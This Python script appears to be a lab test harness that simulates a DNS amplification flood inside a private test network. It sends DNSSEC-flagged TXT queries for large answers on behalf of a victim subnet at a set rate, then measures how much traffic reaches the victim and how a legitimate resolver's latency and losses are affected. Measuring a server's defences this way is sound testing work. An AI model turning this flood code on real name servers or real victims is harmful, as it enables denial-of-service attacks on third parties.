# SPDX-License-Identifier: AGPL-3.0-only
"""flood.py SERVER SECONDS QUERIES_A_SECOND: somebody asks the name server for
large answers in the name of 10.99.1.0/24, and a resolver at 10.99.2.1 asks as
ever. Prints what reached the victim, and how the resolver fared. It runs in the
network that run.sh made."""
import random
import socket
import struct
import subprocess
import sys
import threading
import time

server, seconds, rate = sys.argv[1], float(sys.argv[2]), int(sys.argv[3])


def query(name, kind):
    labels = b"".join(bytes([len(x)]) + x.encode() for x in name.strip(".").split("."))
    return struct.pack(">HHHHHH", random.randrange(65536), 0x0100, 1, 0, 0, 1) + labels + b"\0" + struct.pack(">HH", kind, 1) + b"\0" + struct.pack(">HHIH", 41, 1232, 0x8000, 0)


sent = got = 0
stop = time.monotonic() + seconds


def attack(n):
    global sent, got
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.bind((f"10.99.1.{n + 1}", 0))
    s.setblocking(False)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 1 << 22)
    q = query(f"sel1._domainkey.signed{n}.example", 16)
    start, k = time.monotonic(), 0
    while (now := time.monotonic()) < stop:
        while k < (now - start) * rate / 4:
            try:
                s.sendto(q, (server, 53))
                sent += len(q)
            except OSError:
                pass
            k += 1
        try:
            while True:
                got += len(s.recv(4096))
        except OSError:
            time.sleep(0.0005)


threads = [threading.Thread(target=attack, args=(n,)) for n in range(4)] if rate else []
for t in threads:
    t.start()
time.sleep(1)
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.bind(("10.99.2.1", 0))
s.settimeout(0.5)
took, lost = [], 0
# The victim's own resolver, which asks again over TCP if it is told to.
own = subprocess.Popen(["dig", "+time=1", "+tries=3", "-b", "10.99.1.1", f"@{server}", "shop1.example", "A"], stdout=subprocess.PIPE, text=True)
while time.monotonic() < stop - 0.5:
    t = time.monotonic()
    s.sendto(query(f"shop{random.randrange(1000)}.example", 1), (server, 53))
    try:
        s.recv(4096)
        took.append(time.monotonic() - t)
    except socket.timeout:  # AlmaLinux 9 has Python 3.9
        lost += 1
    time.sleep(0.02)
for t in threads:
    t.join()
took.sort()
v = own.communicate()[0]
print(f"asked with {sent * 8 / seconds / 1e6:5.1f} Mbit/s, the victim gets {got * 8 / seconds / 1e6:5.1f} Mbit/s; a resolver: {len(took)} answers, {lost} lost, "
      f"middle {took[len(took) // 2] * 1000 if took else 0:.1f} ms; the victim itself meanwhile: {'over TCP' if '(TCP)' in v else 'served' if 'NOERROR' in v else 'no answer'}")
